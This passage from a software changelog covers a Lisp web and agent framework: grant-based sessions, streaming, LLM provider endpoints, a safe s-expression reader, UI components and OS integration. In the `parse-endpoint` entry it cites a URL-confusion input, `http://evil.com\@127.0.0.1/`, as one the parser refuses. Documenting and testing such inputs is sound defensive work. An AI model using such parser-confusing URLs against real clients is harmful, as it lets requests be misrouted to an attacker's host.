  response that sets one of the headers `wrap-security-headers` manages to NIL is sent without
  that header; before, the NIL entry was passed on. The embed panel uses this to drop
  `X-Frame-Options`.

- **praxeon/web: the chat page can read its updates from a Server-Sent Events stream instead of
  polling** (part of #67). `make-app` takes `:transport`, `:poll` (the default) or `:sse`. With
  `:sse`, `GET /api/events` streams what `GET /api/progress` would answer, whenever it changes:
  new transcript items, the status line and the token count. Each event's id is the page's
  cursor, so a browser that reconnects sends it back as `Last-Event-ID` and gets nothing twice;
  a cursor from a conversation that has been replaced gets the whole new transcript, as a poll
  does. The page opens an `EventSource` instead of polling. A conversation with an open stream is
  not dropped as idle, and a stream that ends counts as a request to it.
  - `start` and `serve-forever` take `:transport :auto` (the default), `:poll` or `:sse`. `:auto`
    streams on `:hunchentoot` and polls on `:woo` and `:uv`. `:sse` is refused on `:woo`, whose
    handlers all run on one event-loop thread. On `:uv` each open page holds one of the server's
    workers, two by default, so `:auto` polls there.
  - With grants, an `EventSource` cannot send the session header. The page asks
    `POST /embed/stream-ticket`, with the session header, for a ticket, and opens
    `/api/events?ticket=…`. A ticket can be used once, within 30 seconds
    (`make-session-table :ticket-seconds`), while its session is open, through
    `praxeon/web-session:issue-ticket` and `redeem-ticket`. The stream ends when its session does.
    An open stream does not keep its session from going idle: it checks with
    `praxeon/web-session:session-open-p`, which does not count as a use.
  - `praxeon/web` now declares `parenscript`, which hyperion already loads.

- **praxeon/web: a service that takes signed grants and gives each browser a session** (part of
  #67, for #90). `make-app`, `start` and `serve-forever` take `:grant-verifier` (a
  `praxeon/ceiling` verifier), `:audience` (the name this service's grants are minted for) and
  `:sessions` (a `praxeon/web-session:make-session-table`, which sets `:idle-seconds`, 30 minutes
  by default, and `:max-seconds`, 12 hours). With them, `POST /embed/session` takes
  `Authorization: Grant <token>` and answers `{"session": ID, "idle_seconds": N, "max_seconds":
  N}`; every other route needs `Authorization: Session <ID>` and is answered 401 without one.
  The conversation is the grant's principal's, and `:make-agent` is called with the principal and
  a grant. Each turn runs on an agent made from the grant of the session that sent the message:
  when that grant's capabilities, token cap or call cap differ from the ones the agent was made
  from, `:make-agent` is called again and the conversation moves to the new agent, so a grant
  with fewer capabilities takes effect at the next turn and the transcript goes on. A grant can
  be exchanged for sessions any number of times until it expires, so keep grants short-lived.
  A session ends when its grant expires, if it has not ended before: the host mints a new grant
  for the page to exchange. `max_seconds` is the earlier of the table's limit and the grant's
  expiry, and `praxeon/web-session:open-session` takes `:expires-at` for this. A turn whose
  session's grant expired while it waited behind another ends in `praxeon/ceiling:grant-invalid`
  without running. `make-app`'s `:clock` is also the clock of the session table it makes when
  `:sessions` is not given, and the one a grant's expiry is checked against. Ended sessions are
  removed on the same sweep as stale conversations, and `praxeon/web-session:prune-sessions`
  removes them on demand. `make-app` refuses an `ed25519-verifier` with no key.
  `make-app` refuses `:grant-verifier` without a non-empty `:audience`, because a grant
  minted for another service would otherwise open a session here. A grant for another audience,
  or with no principal, is refused even if the app's own verifier accepts it.
- **praxeon/web: a key's conversation expires when it is idle, and every transcript item names
  its turn** (part of #67). With `:conversation-key` or `:grant-verifier`, a key's conversation
  and its agent are dropped once no request has reached them for `:conversation-idle-seconds`
  (a new argument to `make-app`, `start` and `serve-forever`; 30 minutes by default, the same as
  a session's idle limit), no turn of theirs is running, and their last turn ended at least that
  long ago, so the reply to a turn that ran past the limit is kept for the page. The key's next
  request finds its
  conversation stale, calls `:make-agent` again and starts with an empty transcript, and any
  request removes every stale conversation if a minute has passed since that was last done.
  Before this, conversations were kept for the app's lifetime. A page still open on a dropped
  conversation is not left showing nothing: the page's cursor now names its conversation, and
  the next poll from the old one replaces the transcript with the new conversation's under a
  notice that a new conversation has started. A cursor that is a bare index, with no
  conversation named, is treated the same way. `make-app` returns, as a second value, a function
  that returns how many conversations it holds. Every transcript item now carries `:turn N`, numbered from 1 in each
  conversation, so a `:turn-ended` item says which turn it ends when two tabs send messages
  close together. `:make-agent` no longer runs under the lock every key's requests take, so a
  slow first request holds up only the requests with its own key; two first requests with one
  key still make one agent. A turn's reply and its `:turn-ended` item are now published, and its
  status line cleared, before the next queued turn starts.
- **praxeon/actor: `move-conversation` moves an agent's conversation onto another agent** (part
  of #67). It copies the history and the state needed to read it as before: retrieved context,
  offloaded and cleared tool results with their store, the untrusted-content records and the
  turn guard, and the thread memory. The new agent keeps its own provider, system prompt, means
  and budgets.
- **praxeon/ceiling: a grant as one string** (part of #67). `encode-grant-token` signs a grant's
  JSON with an `aion/signature` private key and returns `base64url(payload).base64url(signature)`,
  unpadded. `decode-grant-token` returns the payload and signature for `verify-grant`, and signals
  `grant-invalid` for anything else. `make-ed25519-verifier` now also takes an `aion/signature`
  public key.

- **praxeon/web: one conversation per key, a transcript every tab reads in full, and an item
  that marks the end of each turn** (part of #67). `make-app`, `start` and `serve-forever` take
  `:conversation-key`, a function of the Clack env that returns the request's key (normally the
  signed-in principal's id), and `:make-agent`, a function of a key that returns a fresh agent.
  Requests with an `equal` key share a conversation; a request whose key is NIL is answered 403.
  Without `:conversation-key` there is one conversation over `:agent`, as before, and `make-app`
  refuses `:conversation-key` without `:make-agent`, or with `:agent`. Each conversation
  publishes its transcript to a `hyperion/channel` as items (`:user`, `:assistant`, and one
  `:turn-ended` with `:outcome :ok` or `:error` per turn), so two tabs on one conversation both
  see every message; before, whichever tab polled first took it. A turn's reply is now rendered
  by the poll that reads it. `praxeon/web` no longer depends on `sb-concurrency`.
- **`praxeon/llm:provider-endpoint` says where a provider sends its requests, and
  `endpoint-loopback-p` says whether that is this machine** (#1034). An app that keeps model
  requests on this machine no longer has to read `oai-base-url` through `praxeon/llm::`.
  - `provider-endpoint` returns an `endpoint`, with `endpoint-scheme` (`"http"` or `"https"`),
    `endpoint-host` (lowercase, an IPv6 address without brackets) and `endpoint-port` (the
    scheme's default when the URL names none).
  - It has methods for `anthropic`, `openai-compatible`, the remote embedding providers
    (`openai-compatible-embeddings`, `voyage-embeddings`), `voyage-reranker`, and
    `praxeon/image`'s `openai-images` and `google-images`. Each method reads the setting that
    the provider builds its request URLs from.
  - It returns NIL for a provider whose destination is not known, such as one that runs in this
    process or a class with no method of its own.
  - `endpoint-loopback-p` is true for `localhost`, 127.0.0.0/8, `::1`, and an IPv6 address
    carrying an IPv4 loopback address. It decides from the text without a DNS lookup, so it
    returns NIL for another name that resolves to loopback, and for NIL.
  - `parse-endpoint` reads an http or https URL into an `endpoint`. It signals an error for
    anything else, and for an authority that HTTP clients read in different ways: one with a
    backslash, whitespace, a control character or more than one `@`, or a host outside brackets
    with `[` or `]` in it. `http://evil.com\@127.0.0.1/` goes to `evil.com` in some clients, so
    it is refused rather than reported as loopback.
  - The egress hook (#988) is to receive this same value.
  - An OpenAI-compatible tool call whose arguments are not JSON, such as arguments cut off when a
    reply ends with `finish_reason: "length"`, signals `provider-request-failed`, whether the
    reply was streamed or not. Before, the tool was called with an empty object. Arguments that
    are empty or missing are still an empty object.

- **praxeon/image: the generate-image means offers the model a `mask`, so it can change only part
  of an image** (#946). With `:resolve-reference` and a provider that takes a mask
  (`image-provider-accepts-mask-p`, true for OpenAI), the tool schema offers `mask`: a reference,
  resolved by the same `:resolve-reference` function as `reference_images`, to a PNG with
  transparency the size of the first reference image. It is checked as a `:mask` given to
  `generate-image` is, and refused before any request with `image-input-invalid` when it does
  not fit. The `:image-usage` event of a request with a mask carries `:mask t`. Google's provider
  is not offered `mask`, and one the model gives anyway is refused with the reason.
- **`aion/sexp`: a safe reader and writer for s-expression data from outside the program**
  (#972). `read-data` accepts plain data only -- lists, dotted pairs, strings, integers, ratios,
  floats, `t`, `nil`, keywords that already exist, and the symbols in its `:symbols` list -- and
  signals `aion/sexp:unsafe-data`, with a `reason`, for anything else. It is a parser of its
  own, not `cl:read`, so it interns nothing (`:intern-keywords t` allows new keywords), refuses
  every `#` form (`#S`, `#.`, `#+`, `#P`, `#n=`, `#(` and the rest), quote and backquote,
  `|escaped|` symbols and package prefixes, and keeps its own stack, so deep nesting is
  `unsafe-data :too-deep` and never a `storage-condition`. Limits: `:max-depth` (64),
  `:max-elements` (100 000, each list and each atom counted once), `:max-string-length` (65 536), `:max-number-digits` (100) and
  `:max-input` (1 MiB characters), each also a special variable. A float's type follows its
  exponent marker, not `*read-default-float-format*`; an exponent past a float's range is
  `:number-out-of-range` and `1/0` is `:division-by-zero`. Symbol tokens are folded to upper
  case, as the standard reader folds them. `write-data` and `write-data-to-string` write only
  what `read-data` accepts, and refuse anything else before writing a character, including a symbol whose name would read back as a number or as CL's `t` or `nil`. An app that
  reads data it did not write with `cl:read`, even with `*read-eval*` nil, should move to it.
- **`hyperion/kit/dock`: a panel that loads its contents from a route into an element the page
  already has** (part of #67). It is for a second view beside a page's own content, such as a
  chat or a help pane.
  - `dock-panel` writes a `<section>` that htmx fills from a URL. It has no width, position or
    overlay of its own, so it fills the column, tab or drawer it is put in and resizes with it.
    With `:load :at-once` (the default) it loads with the page, also inside a tab that is not
    shown, and switching tabs does not reload it. With `:load :on-open` it loads the first time
    it receives the event `hy-dock-open`.
  - `dock-launcher` writes a button that shows and hides a panel and keeps `aria-expanded` in
    step. `dock-js`, included once per page, makes it work and sends `hy-dock-open` to a panel it
    opens. A page's own tab or drawer code can send the same event.
  - Nothing in it loads a script or changes `window.htmx`; the page's own htmx loads the
    contents. `dock-panel` signals when its content URL is not http, https or relative
    (`hyperion/kit/page:safe-href-p`), because the host's htmx would fetch a `data:` or
    `javascript:` URL. `*dock-id*` is the default id, `hy-dock`. The styles are in `kit.css`.

- **hyperion/appearance: text-size roles, a UI font and a prose font, and a focus-ring colour**
  (#981). `appearance-css` writes seven text-size tokens: `--hy-text-caps` 0.6875rem,
  `--hy-text-meta` 0.75rem, `--hy-text-dense` 0.8125rem, `--hy-text-body` 0.875rem,
  `--hy-text-heading` 1rem, `--hy-text-title` 1.25rem and `--hy-text-prose` 1.0625rem. It also
  writes two font tokens: `--hy-font-ui`, a system-ui stack, and `--hy-font-prose`, a serif
  stack. Bulma's `--bulma-size-1` to `--bulma-size-7` are unchanged.
  - `make-appearance-table` takes `:type-scale` and `:fonts`, plists merged over
    `*default-type-scale*` and `*default-fonts*`. It signals on an unknown role or font, a value
    that is not a string, or a value containing `;`, `{`, `}`, `<` or a newline.
  - `--hy-focus-ring` is a new colour token in every scheme and contrast setting:
    `#485fc7` light, `#7a9cff` dark, `#0033cc` light high-contrast and `#ffd400` dark
    high-contrast. `appearance-contrast-failures` checks it at 3:1
    (`*minimum-ring-contrast*`) against `:surface`, `:surface-raised` and `:header`
    (`*ring-backgrounds*`) in every look, and each failure now carries `:required`, the ratio it
    was held to. An app whose table sets one of those backgrounds may now get ring failures it
    did not get before.
  - In the gradient look, primary and danger buttons get hover (a grey layer over the
    background), press (`filter: brightness(0.92)`) and `:focus-visible` (a 2px
    `--hy-focus-ring` outline) rules.
  - `kit.css` uses the text roles instead of Bulma's sizes. A selectable row's focus outline is
    `--hy-focus-ring`, and the segmented-control, toggle-group, toolbar and confirm buttons get
    hover, press and focus rules.

- **hyperion/kit: a list toolbar and a properties panel** (#981, part four). `hyperion/kit` now
  also depends on `hyperion/list`.
  - `hyperion/kit/toolbar:list-toolbar` takes a `hyperion/list` state and writes a GET form with
    `role="search"`: a search field for a `:text` filter (`:search`), a select for each
    `:values` filter (`:filters`, with an "All" option first), a select of sort keys
    (`:sorts`), and an Active/Trash segmented control for a `:values` filter (`:trash`). The
    list's other parameters and the page's own parameters are hidden fields, and the page is
    left out, so a new search starts on page 1. With an htmx target the form re-requests the
    list 300ms after typing stops, when a select changes, and on submit. It signals when a name
    is not a filter or sort key of the right kind, and, on that request only, when the trash
    filter's choices for the request leave out `:trash-value`. The submit button is labelled by
    `:submit-label`, "Apply" by default, so it does not share the search field's name.
  - `hyperion/kit/toolbar:toolbar-js`, included once per page, makes the toolbar's requests
    carry the same parameters `list-href` writes for the same change: it sends them to the
    page's own path, leaves out a filter set to All and the default sort key, and drops the
    direction when the sort key changes.
  - `hyperion/kit/panel:selectable-row` returns the attributes, for Spinneret's `:attrs`, of a
    row that loads an item's properties into a `panel-region`, and `row-activator` writes the
    `<button>` for the row's first cell that does the same. The button is what a keyboard
    reaches, and Enter and Space press it; the row is not a tab stop and has no role. A click on
    the row also loads the panel, unless it comes from a link, button or form field inside the
    row. `properties-panel` writes the panel, an `<aside>` named by its title with a close
    button. `panel-js` marks the chosen row with `aria-current="true"`, and the close button or
    Escape empties the panel and returns focus to that row's button.
  - `hyperion/list` exports `list-param-name`, the query-parameter name a spec reads for a
    filter or setting; `list-carried-params`, the hidden fields a GET form for the list needs;
    and the spec readers `list-spec-sorts`, `list-spec-default-sort`, `list-spec-filters` and
    `list-spec-hx-target`.
  - `kit.css` styles the toolbar, the chosen row, the row's button and the panel.
- **hyperion/list: a filter's choices can depend on the request** (#1014). The `:values` of a
  filter given to `hyperion/list:make-list-spec` may be a function of the request's env instead
  of a list of strings, for choices such as the projects the signed-in user may see.
  `read-list-state` calls it once per request, keeps the request's value only when it is one of
  the returned strings, and drops any other value, as it drops a value outside a fixed list.
  The new `hyperion/list:filter-choices` returns the choices for that request; `list-href`
  checks a value against them, and `hyperion/kit/toolbar:list-toolbar` shows them as the
  select's options. A function that returns anything but a list of strings signals an error.

- **hyperion/kit: dialogs, a destructive-action confirm and an undo notice** (#981, part
  three). The new package `hyperion/kit/dialog`; `hyperion/kit` now also depends on
  `parenscript`, which `hyperion` already loads.
  - `dialog` writes a closed native `<dialog>` named by its title through `aria-labelledby`,
    with a close button. `dialog-opener` writes the button that opens it; with `:href`, htmx
    loads the dialog's contents first and the dialog opens when they have settled.
  - `confirm-dialog` writes a dialog whose form posts to `:action-href` with htmx. Cancel is on
    the left and has the initial focus, so Enter cancels; the action is on the right, labelled
    by `:action-label` and styled as danger. The action is disabled while its request is in
    flight, so a double click posts once. The dialog closes when the request succeeds. It
    signals unless `:action-href` and `:action-label` are given, and when `:action-href` has a
    scheme other than `http` or `https`, such as `javascript:`, because the form's action is
    where a browser without htmx submits it.
  - `notice-region` writes an empty `role="status"` live region, and `undo-notice` writes a
    notice with Undo and Dismiss buttons and no timer. With `:oob t` a handler can return the
    notice with any response and htmx appends it to the region.
  - `dialog-js` returns the script for all of them, to include once per page. Escape closes a
    dialog, and closing it returns focus to the button that opened it, including in browsers
    where clicking a button does not focus it. The browser itself focuses the dialog's
    `autofocus` element when it opens.
  - `kit.css` styles the dialogs and notices.

- **hyperion/kit: a page header, breadcrumbs, an empty state, a segmented control and a toggle
  group for collection pages** (#981, part two). A new opt-in system, `hyperion/kit`. Each
  component writes into Spinneret's `*html*`, like `hyperion/list:pager`, and is styled by
  `(hyperion/assets:url :kit)` in the `--hy-*` tokens of `hyperion/appearance`.
  - `hyperion/kit/page:page-header` takes a title, which becomes the page's `<h1>`, and
    optionally `:subtitle`, `:breadcrumbs` and `:actions`. `:actions` is a function that writes
    the action buttons.
  - `hyperion/kit/page:breadcrumbs` takes `(label . href)` items and writes an ordered list in a
    `<nav>` with an `aria-label`. The last item is the current page: it has
    `aria-current="page"` and is not a link. The separators are drawn by CSS, so a screen
    reader does not read them.
  - `hyperion/kit/page:empty-state` writes a heading, one line of text and an optional primary
    link.
  - A breadcrumb href or an empty state's `:action-href` becomes a link only when it has no
    scheme or its scheme is `http` or `https`. Any other, such as `javascript:` or `data:`, is
    left out of the page, and the label is written as plain text. Nothing is signalled. The
    check is exported as `hyperion/kit/page:safe-href-p`.
  - `hyperion/kit/toggle:segmented-control` (exactly one option pressed) and
    `hyperion/kit/toggle:toggle-group` (any number pressed) write buttons with `aria-pressed`
    in a `role="group"` with an `aria-label`. Each button loads its href with htmx.
    `segmented-control` signals when `:selected` does not name exactly one option.
  - `hyperion/assets` serves the new stylesheet `kit.css` under the key `:kit`, so
    `(hyperion/assets:assets)` now has five entries.

- **hyperion/appearance: theme, contrast and look as one visitor setting, and the `--hy-*`
  appearance tokens** (#981, part one). A page's appearance is three attributes on `<html>`:
  `data-theme` (`light` or `dark`), `data-contrast` (`normal` or `high`) and the new
  `data-look` (`flat` or `gradient`). The default for theme and for contrast is the system:
  with the attribute absent, `prefers-color-scheme` and `prefers-contrast: more` decide. With
  `data-look` absent the look is flat.
  - `make-appearance` and `appearance-from-strings` build the setting, and `html-attributes`
    returns the attributes for `<html>`, leaving out any setting that follows the system.
  - `read-appearance` and `persist-appearance` are a store protocol.
    `make-cookie-appearance-store` keeps the setting in one cookie, named `appearance` by
    default, for example `dark.system.gradient`. An app that stores it elsewhere supplies its
    own store.
  - `make-appearance-table` takes token values for the light, dark, light high-contrast and dark
    high-contrast schemes, merged over hyperion's defaults. Each scheme has a `:gradient` plist
    for the values the gradient look changes. `appearance-css` writes CSS for every combination,
    plus `--hy-space-1` to `--hy-space-7` (a 4px base).
  - The tokens are `--hy-surface`, `--hy-surface-raised`, `--hy-header`, `--hy-button`,
    `--hy-button-primary` and `--hy-button-danger`, each with a `-text` token. Their names are
    the same in both looks. A background token is a colour in the flat look and may be a
    `linear-gradient` in the gradient look, so use it with `background:`, not
    `background-color:`.
  - In the gradient look, the CSS also applies the tokens to Bulma's `.button.is-primary`,
    `.button.is-danger`, `.navbar`, `.modal-card-head`, `.card-header`, `.box` and `.card`,
    with `background:`, so a plain colour given as a gradient-look value replaces Bulma's own
    background. The outlined, light and inverted button variants keep Bulma's colours.
  - A browser without the `prefers-contrast` media feature (Chrome before 96, Firefox before
    101) shows the light, flat look on a page that sets no `data-contrast`.
  - The text roles are their own tokens: see the entry for the text roles, fonts and focus ring.
    Bulma's `--bulma-size-1` to `--bulma-size-7`, set through `hyperion/assets:theme`, are
    unchanged.
  - `appearance-contrast-failures` checks every text token against its background in all eight
    combinations, at WCAG AA (4.5:1). For a gradient it checks every stop and 19 points between
    each pair of stops. A button's text (`:button`, `:button-primary`, `:button-danger`) is also
    checked on hover, under the grey hover layer, and when pressed, at `brightness(0.92)`, and
    each failure names its `:state` (`:resting`, `:hover` or `:pressed`). Hyperion's own table
    passes; its dark danger button's text is `#000000`, because `#0b0c0e` fell to 4.46:1 when
    pressed. An app calls the check in its own tests on its own table. `contrast-ratio` and
    `relative-luminance` are exported.

- **praxeon/actor: every deliberation step records how many of the prompt's estimated tokens came
  from each source** (#317, step D). `praxeon/actor:request-messages` returns a third value, and
  `praxeon/actor:prompt-breakdown` computes it: a plist of estimated tokens under `:system`,
  `:observations` (the thread's observations sent in place of observed messages), `:facts`
  (recalled subject facts), `:context` (the other context items and the block's framing),
  `:tool-results` and `:messages`. Every part except `:system` adds up exactly to the estimate.
  `deliberate` returns it as a third value, and each `:usage` event carries it as `:breakdown`.
  Every step also logs one info line through `aion/log`, "praxeon/actor: prompt tokens", with
  the breakdown beside the provider's four counts. The line holds counts only, no prompt text.
  `praxeon/ceiling:meter` takes `:breakdown-fn`, and `record-usage` takes `:breakdown`; either
  one keeps the plist on the usage line as `:breakdown`, and it is not charged. These are
  estimates, characters over `*chars-per-token*`, not the provider's count.

- **hyperion/desktop: `run-app :placement-file` now reopens the window where it was last time
  on macOS too** (part of #485). Before, macOS accepted the option and ignored it. The file
  holds the same one line as on Windows, with the frame in Cocoa points. When the window opens,
  the saved frame is shrunk to fit the visible frame (the screen less the menu bar and the
  Dock) of the screen it overlaps most, then moved the shortest distance that puts it inside;
  a frame that overlaps no screen opens the window centred. A window saved zoomed opens zoomed.
  The file is rewritten after each move, when a resize by dragging ends, on zoom and on close,
  and not while the window is minimised or full screen. Windows does not move a saved frame
  into a screen: it opens the window centred when the frame does not fit (#926). New
  `hyperion-view --restore-placement PATH X0 Y0 X1 Y1 ...` prints where a saved frame would
  open for a given list of screens, without opening a window. Rebuild `hyperion-view` to get
  it.

- **cons: `cons init NAME --template web --db sqlite` or `--db postgres` scaffolds a web app
  with a database, and every web app gets a test suite that starts it** (#711).
  - With `--db`, the generated `src/db.lisp` makes one mnemosyne pool from `DATABASE_URL` and
    gives that pool to a session store (`hyperion/session-db:make-db-store`), to a user store
    (`hyperion/auth-db:make-db-auth`), and to `hyperion/db-connection:wrap-connection`, which
    lends each request its own connection in `*db*`. The page counts visits in the session.
    SQLite uses `data/NAME.db` when `DATABASE_URL` is unset; Postgres requires it. A `start`
    that fails closes the pool it opened. In every web app, with or without `--db`, a second
    `start` while the app is running is refused.
    `.env.example` carries the line, and the generated `.gitignore` covers `data/`.
  - The web template now declares `aion/uv` and `aion/log`, its `start` logs which server
    `hyperion/server:default-server` chose and why (`server chosen server=uv
    reason=preferred`), and it no longer passes `:workers`, so `:uv` gets
    `default-workers` (#710).
  - The generated `tests/NAME-tests.lisp` starts the app on a free port, sends GET / over a
    socket and checks that `hyperion/server-uv`'s handler answered. With `--db` it also checks
    that two requests with the session cookie count two visits and that the session is in the
    database. They load the project's `.env` first, as `start` does. A Postgres app's tests
    skip when `DATABASE_URL` is unset there and in the environment.
  - A template manifest may offer `:options`; each choice adds dependencies, files that
    replace or add to `files/`, and markers (`cons/docs/templates-design.md` §4). New in
    `cons/init`: `template-options`, `template-option-choices`, `templates-with-option`,
    `template-variants`, and `scaffold`'s `:options`. `cons template check` builds every
    variant.
  - The docstrings of `make-db-store`, `make-db-auth` and `wrap-connection`, and the hyperion
    user guide, now say to give every store the same pool, never one shared connection.

- **praxeon/actor: an agent can send its thread's observations in place of the messages they
  were distilled from** (#317, step C). `(praxeon/actor:attach-thread-memory agent store subject
  thread observer &key facts-budget replace-at read-tool)` gives an agent a thread memory:
  - after every turn, `run-turn` (and `continue-turn`) gives the observer the agent's history,
    which returns at once; the history stays the full record;
  - facts about the subject are recalled within `:facts-budget` (1000 estimated tokens) and
    attached after the cache marker with the agent's other context items;
  - **`:replace-at` is NIL by default, which never replaces**, until #317's benchmark measures a
    value. Once the observed messages reach it, what is sent is the system prompt, then a user
    message with the thread's observations as its first part, carrying the cache marker, then the
    rest of the history, trimmed as before, with the observations counted against its budget.
    **Nothing unobserved is cut:** the cut is the last message the user wrote at or before the
    observer's mark and before any skipped window, so a turn cut mid-exchange is sent whole, a
    tool's result is never sent without its call, and a window the observer gave up on stays
    raw; with no observations nothing is cut. The observations are rendered in a fixed order
    (`thread-observations-text`), each on one line with its content's line breaks collapsed and
    `[` escaped, so the part up to the marker is byte-identical from turn to turn until a
    distillation or a reflection changes them;
  - an observation from untrusted content is labelled in that part and makes the turn untrusted;
  - `read-observed-messages`, registered unless `:read-tool nil` with `:max-per-turn 5`,
    returns the messages an observation, or the observations a condensed one replaced, came
    from, at most `*read-result-max-characters*` of them. When the observation or those messages
    are untrusted it says so in its answer and marks the turn untrusted, and a call to it in the
    history counts as untrusted for an agent rebuilt from it.

- **`scripts/check-dyld-log.lisp carried LOG BUNDLE FILE-NAME`** (#899) reads a
  `DYLD_PRINT_LIBRARIES` log and fails (exit 1) when a process has a copy of FILE-NAME from
  outside BUNDLE still loaded, exits 0 when the bundle's copy was loaded and no other, and 3
  when neither was. `scripts/dyld-libraries.lisp` exports `carried-findings`.
  `scripts/verify-bundle-macos.sh` now uses it for every `--require-carried` library, so a
  bundle passes only when the system copy is not also loaded beside the carried one. The dyld
  log reader also applies a `move delayed to loaded` line to the image it names in the delayed
  state, which before could be another image with the same file name.

- **`praxeon/examples/sqlite-probe`** (#899): a headless app that runs `retrieve-similar` and
  `retrieve-hybrid` on SQLite and checks that the library it called is the bundle's, at the
  pinned version. `desktop-release.yml`'s new `sqlite-probe` job builds and runs it on Linux,
  macOS and Windows, uploads nothing, and the `manifest` job needs it.

- **hades: `reveal-path` shows a file or directory in the system file manager, and `open-url`
  opens a web page in the default browser** (#820), with no shell. `(hades/open:reveal-path path
  :select t)` selects the item in its folder: `explorer.exe /select,"<path>"` on Windows,
  `open -R` on macOS, and on Linux the `org.freedesktop.FileManager1` `ShowItems` call through
  `dbus-send`, falling back to `xdg-open` on the folder. Without `:select` it opens the
  directory, or the directory holding a file, with `ShellExecuteW` on Windows and `xdg-open` on
  Linux; on macOS it always uses `open -R`, because `open` on an app bundle launches it. A string
  path is read as a native file name, so `[`, `*` and `?` are ordinary characters.
  `(hades/open:open-url url)` takes http and https URLs made of the characters RFC 3986 allows,
  opens them with `ShellExecuteW` on Windows, and signals `unsupported-url` for anything else.
  Both return `:opened`, or `:not-available` with `:no-display`, `:no-program` or `:failed`, and
  neither waits for the program. A missing path signals `path-not-found`. New systems
  `hades/open` and `hades/program`; `hades` loads both. `hades/program:find-program` searches
  only the absolute directories on `PATH`.
- **aion/windows: `system-windows-directory` and `shell-open`** (#820).
  `(aion/windows:system-windows-directory)` returns the Windows directory from
  `GetSystemWindowsDirectoryW`, not from the `SystemRoot` environment variable.
  `(aion/windows:shell-open target)` opens a URL or file with the program registered for it
  through `ShellExecuteW` and the `open` verb, with no command line and no shell, and returns `t`
  when it started. It does not check the target; `hades/open:open-url` does. `aion/windows` now
  loads `shell32.dll`.
- **aion/libsecret: a Linux-only binding of libsecret for the Secret Service** (#357). The raw
  calls are in `aion/libsecret/ffi`; `aion/libsecret` has `load-libsecret` (T, or NIL and the
  reason), `with-libsecret-lock`, `with-schema`, `with-attributes`, `make-secret-value`,
  `secret-value-octets`, `check-session-bus`, `check-secret-service`,
  `default-collection-locked-p`, and the condition `libsecret-error` (domain, code, message) with
  `with-gerror`, `locked-error-p` and `service-missing-error-p`. It depends only on `cffi` and
  loads `libsecret-1.so.0` on first use, so it loads on a system without libsecret.
  hades/credentials uses it; an app normally does not.

- **`scripts/with-secret-service.sh COMMAND` runs COMMAND with a new GNOME Keyring on a private
  D-Bus session bus**, unlocked with a random password that is never printed, and deletes the
  keyring afterwards (#357). CI runs the Linux gate through it so the `hades/credentials` live
  tests have a store; a developer can run them the same way without their own keyring being
  touched.

- **hyperion/list: page, sort and filter a list from the query string** (#488). The app
  declares a list once with `hyperion/list:make-list-spec`:
  - sort keys mapped to columns, a default sort, and a `:tiebreak` column, which is required
    when there are sort keys;
  - filters, either a closed set of `:values` or `:text` with a `:max-length`;
  - `:page-size` and the allowed `:page-sizes`.

  The functions:
  - `read-list-state` reads `page`, `size`, `sort`, `dir` and the filters from the request.
    The request can only choose among the declared values: an unknown sort key, a direction
    other than asc or desc, a page that is not 1 to 9 digits, or a size not allowed falls
    back to the default, and `list-state-adjusted` says which. A text filter loses its control
    characters and is cut to its `:max-length`.
  - `list-clauses` gives `:order-by`, `:limit` and `:offset`, with every column taken from
    the spec.
  - `list-href` builds relative links (`?page=2`) that keep the other query parameters, so
    they work under a mounted router and repeat nothing from the request's path.
  - `pager`, `sort-heading` and `page-size-choice` render real links, with `hx-get`,
    `hx-target`, `hx-swap` and `hx-push-url` when a target is given.
  - `:store` with `make-session-list-store` remembers a list's state in the session.

  The new `hyperion/list-db` system adds `fetch-page`, which returns the rows of one page,
  the total, and the state with its page clamped. `hyperion/http` gains `query-string-with`
  and `htmx-request-p`. See `hyperion/docs/list.md`.

- **mnemosyne/query: LIKE and ILIKE take an escape character, and `like-contains` builds a search
  pattern from user text** (#862). `(:like :name pattern :escape "\\")` (Lisp source, a
  one-backslash string) renders `name LIKE ? ESCAPE ?`, with the escape character bound as a
  parameter like the pattern, and `:ilike` takes `:escape` the same way. The escape must be
  exactly one character, not `%` or `_` (which would make the escape itself a wildcard) and
  not a control character, or the query signals `invalid-identifier`.
  - `(mnemosyne/query:like-contains text)` returns `%`, the text with its `%`, `_` and escape
    character escaped, and `%`.
  - `like-escape` escapes without adding the `%`.
  - Both take `:escape`, the backslash by default, and refuse the same escapes as the
    operator.

  Before, there was no way to write `ESCAPE`. SQLite has no default escape character, so a
  user's `%` or `_` in a search term was always a wildcard there, while the same pattern on
  Postgres, whose default is the backslash, was not. An app that searched with
  `(format nil "%~A%" q)` can use `(:like col (like-contains q) :escape "\\")`, and `%`, `_`
  and the escape character in `q` then match only themselves on both. Case still differs:
  SQLite's LIKE ignores the case of ASCII letters and Postgres's does not. For the same
  matches on both, compare `(:lower col)` with `(:lower (like-contains q))`, keeping in mind
  that each backend's LOWER folds its own set of characters.

- **hades/credentials: ask whether a credential store is available, and its name, without
  trying an operation** (#824). `hades/credentials:credential-store-available-p` (`&key
  service`) is true when this system has a usable store and NIL otherwise, with a reason as a
  second value. It never prompts, never writes and never creates an item: on Windows it reads an
  item that does not exist and is false when the logon session has no credential store; on macOS
  it is true wherever the Keychain backend is built, without querying the Keychain, which can
  prompt when locked; on Linux it checks that libsecret is installed, that there is a D-Bus
  session bus and that a program provides the Secret Service, without unlocking anything (#357).
  `hades/credentials:credential-store-name` is "Windows Credential Manager", "macOS Keychain",
  "Secret Service", or NIL on a system with no backend. An app that probed with a `fetch-credential` of a dummy
  account and caught `credential-store-unavailable` can call these instead. `service` is
  accepted and not used yet.

- **aion/fs: make a directory link or a file link without a shell** (#825).
  `aion/fs:make-directory-link` (`link target`) makes a junction on Windows, which needs no
  administrator rights and no Developer Mode, and a symbolic link on macOS and Linux.
  `aion/fs:make-file-link` (`link target`) makes a symbolic link; on Windows that needs Developer
  Mode or the symbolic-link privilege, and without either it signals
  `aion/fs:link-not-permitted`. Both return the link as an absolute pathname, which `link-p` sees
  and `delete-link` removes without touching the target. A relative path is taken against the
  current directory; on Windows `.` and `..` are resolved and a leading `\\?\` is taken off, and a
  UNC target is refused (`:target-unc`). A target that is a link is followed to check what it
  reaches. A failure signals `aion/fs:link-error` (`link-error-target`, `link-error-operation`,
  `link-error-code`) and leaves nothing at the link's path: when the link already exists
  (`:exists`), when the target is missing (`:target-missing`) or of the wrong kind
  (`:target-not-a-directory`, `:target-not-a-file`), or when the operating system refuses (its own
  error code). An app's tests that made links with `cmd /c mklink /J` or `ln -s` can call these
  instead.

- **hermes/blob: reads return the blob's ETag and take `:if-match`, so the bytes served are the
